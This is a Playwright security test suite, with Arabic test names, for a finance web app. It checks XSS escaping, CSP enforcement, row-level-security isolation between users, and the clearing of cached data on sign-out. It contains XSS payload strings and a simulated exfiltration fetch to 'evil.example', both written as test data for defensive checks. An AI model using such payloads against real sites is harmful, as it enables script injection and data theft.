import { test, expect, signUp, signOut, addTx, sql, API, type Creds } from './fixtures';
import { randomUUID } from 'node:crypto';

const PAYLOADS = [`<img src=x onerror="window.__xss='img'">`, `<script>window.__xss='script'</script>`, `"><svg onload="window.__xss='svg'">`, `<iframe srcdoc="<script>parent.__xss='f'</script>">`];

test.describe('XSS في المتصفح الحقيقي (قيم محفوظة في الـ DB ومعروضة في كل الشاشات)', () => {
  test('ملاحظات وأسماء حسابات خبيثة بتتعرض كنص، ومفيش سكربت بيشتغل ولا CSP violation', async ({ page, creds, consoleErrors }) => {
    await signUp(page, creds);
    await page.evaluate(() => { (window as unknown as { __xss?: string }).__xss = undefined; });
    for (const [i, p] of PAYLOADS.entries()) await addTx(page, { amount: String(10 + i), from: 'كاش', note: p });
    await sql(`update accounts set name = $2 where name='فيزا' and user_id=(select id from auth.users where email=$1)`, [creds.email, PAYLOADS[0]]);
    // every screen that prints a note / account name
    for (const tab of ['اليوم', 'السجل', 'المصادر', 'التحليلات']) {
      await page.getByRole('button', { name: tab }).click();
      await page.waitForTimeout(400);
    }
    await page.reload();
    for (const tab of ['السجل', 'التحليلات']) { await page.getByRole('button', { name: tab }).click(); await page.waitForTimeout(400); }
    expect(await page.evaluate(() => (window as unknown as { __xss?: string }).__xss)).toBeUndefined();
    expect(await page.locator('img[src="x"], iframe, svg[onload], script:not([src])').count()).toBe(0);
    await page.getByRole('button', { name: 'السجل' }).click();
    await page.getByRole('searchbox', { name: 'بحث في الملاحظات' }).fill('onerror');
    await expect(page.getByTestId('tx-row').first()).toContainText('<img src=x onerror=');       // shown literally, as text
    expect(consoleErrors.filter((e) => /Content Security Policy|Refused to/i.test(e)), 'CSP blocked something legitimate').toEqual([]);
  });

  test('الـ CSP فعلاً شغّال: سكربت inline مُحقن في الصفحة بيتمنع', async ({ page, creds }) => {
    await signUp(page, creds);
    const violations: string[] = [];
    page.on('console', (m) => { if (/Content Security Policy/i.test(m.text())) violations.push(m.text()); });
    await page.evaluate(() => { const s = document.createElement('script'); s.textContent = 'window.__pwned = 1'; document.head.appendChild(s); });
    expect(await page.evaluate(() => (window as unknown as { __pwned?: number }).__pwned)).toBeUndefined();
    expect(violations.length).toBeGreaterThan(0);
    expect(await page.evaluate(async () => { try { await fetch('https://evil.example/x'); return 'sent'; } catch { return 'blocked'; } })).toBe('blocked');   // exfiltration to a foreign origin is refused too
  });
});

test.describe('RLS من المتصفح: مستخدم تاني مايشوفش ولا يعدّل بياناتي', () => {
  async function api(path: string, token: string, init: RequestInit = {}) {
    return fetch(`${API}${path}`, { ...init, headers: { 'content-type': 'application/json', authorization: `Bearer ${token}`, apikey: 'anon', prefer: 'return=representation', ...(init.headers ?? {}) } });
  }
  async function newUser(): Promise<{ id: string; token: string; email: string }> {
    const email = `r${randomUUID().slice(0, 8)}@e2e.test`;
    const r = await (await fetch(`${API}/auth/v1/signup`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ email, password: 'Passw0rd!x' }) })).json() as { access_token: string; user: { id: string } };
    await api('/rest/v1/rpc/seed_defaults', r.access_token, { method: 'POST', body: '{}' });
    return { id: r.user.id, token: r.access_token, email };
  }

  test('B لا يقرأ ولا يعدّل ولا يحذف ولا يستعيد بيانات A، لا عبر الجداول ولا عبر الـ RPC', async ({ page, creds }) => {
    await signUp(page, creds);                                                       // A = the UI user
    await addTx(page, { amount: '321', from: 'كاش', note: 'سر-A' });
    const [{ id: txId, account_id }] = await sql<{ id: string; account_id: string }>(`select t.id, t.account_id from transactions t join auth.users u on u.id=t.user_id where u.email=$1`, [creds.email]);
    const B = await newUser();

    const read = await (await api('/rest/v1/transactions?select=*', B.token)).json() as unknown[];
    expect(read).toEqual([]);                                                        // RLS: B sees nothing of A's
    expect(JSON.stringify(await (await api(`/rest/v1/transactions?id=eq.${txId}&select=*`, B.token)).json())).not.toContain('سر-A');
    expect(await (await api(`/rest/v1/accounts?id=eq.${account_id}&select=*`, B.token)).json()).toEqual([]);

    const patch = await api(`/rest/v1/transactions?id=eq.${txId}`, B.token, { method: 'PATCH', body: JSON.stringify({ amount_minor: 1 }) });
    expect(await patch.json()).toEqual([]);                                          // 0 rows touched
    for (const [fn, args] of [
      ['delete_transaction', { p_id: txId }], ['restore_transaction', { p_id: txId }],
      ['update_transaction', { p_id: txId, p_patch: { amount_minor: 1 }, p_base_version: 1 }],
      ['create_transaction', { p: { kind: 'expense', account_id, amount_minor: 1, client_id: randomUUID() } }],
    ] as const) {
      const r = await api(`/rest/v1/rpc/${fn}`, B.token, { method: 'POST', body: JSON.stringify(args) });
      const txt = await r.text();
      expect(txt, `${fn} leaked A's data`).not.toContain('سر-A');
    }
    const [row] = await sql<{ amount_minor: number; deleted_at: string | null; n: number }>(`select amount_minor, deleted_at, (select count(*) from transactions where account_id=$2)::int n from transactions where id=$1`, [txId, account_id]);
    expect(row).toMatchObject({ amount_minor: 32100, deleted_at: null, n: 1 });      // A's row untouched; nothing got attached to A's account

    // and without any session (anon key only) nothing in `public` is reachable
    const anon = await api('/rest/v1/transactions?select=*', 'eyJhbGciOiJIUzI1NiJ9.eyJyb2xlIjoiYW5vbiJ9.sig');
    expect(anon.status).toBe(403);
  });

  test('B يسجّل دخول في نفس المتصفح بعد A: مفيش بيانات A متبقية في الشاشة', async ({ page, creds }) => {
    await signUp(page, creds);
    await addTx(page, { amount: '999', from: 'كاش', note: 'خصوصي-A' });
    await signOut(page);
    await page.waitForTimeout(1500);                                                 // the cache writer is throttled: give any stray save time to (wrongly) land
    const other: Creds = { email: `b${randomUUID().slice(0, 8)}@e2e.test`, password: 'Passw0rd!x' };
    await signUp(page, other);
    await expect(page.getByText('خصوصي-A')).toHaveCount(0);
    await expect(page.getByTestId('tx-row')).toHaveCount(0);
    expect(await page.evaluate(() => JSON.stringify({ ...localStorage }) + document.cookie)).not.toContain('خصوصي-A');
    const idb = await page.evaluate(async () => { const dbs = (await indexedDB.databases?.()) ?? []; let all = ''; for (const d of dbs) { if (!d.name) continue; all += await new Promise<string>((ok) => { const rq = indexedDB.open(d.name!); rq.onsuccess = () => { const db = rq.result; const names = [...db.objectStoreNames]; if (!names.length) return ok(''); const tx = db.transaction(names); let out = ''; let left = names.length; names.forEach((n) => { tx.objectStore(n).getAll().onsuccess = (e) => { out += JSON.stringify((e.target as IDBRequest).result); if (--left === 0) ok(out); }; }); }; rq.onerror = () => ok(''); }); } return all; });
    expect(idb).not.toContain('خصوصي-A');                                          // the offline cache of the previous user was wiped on sign-out
  });
});
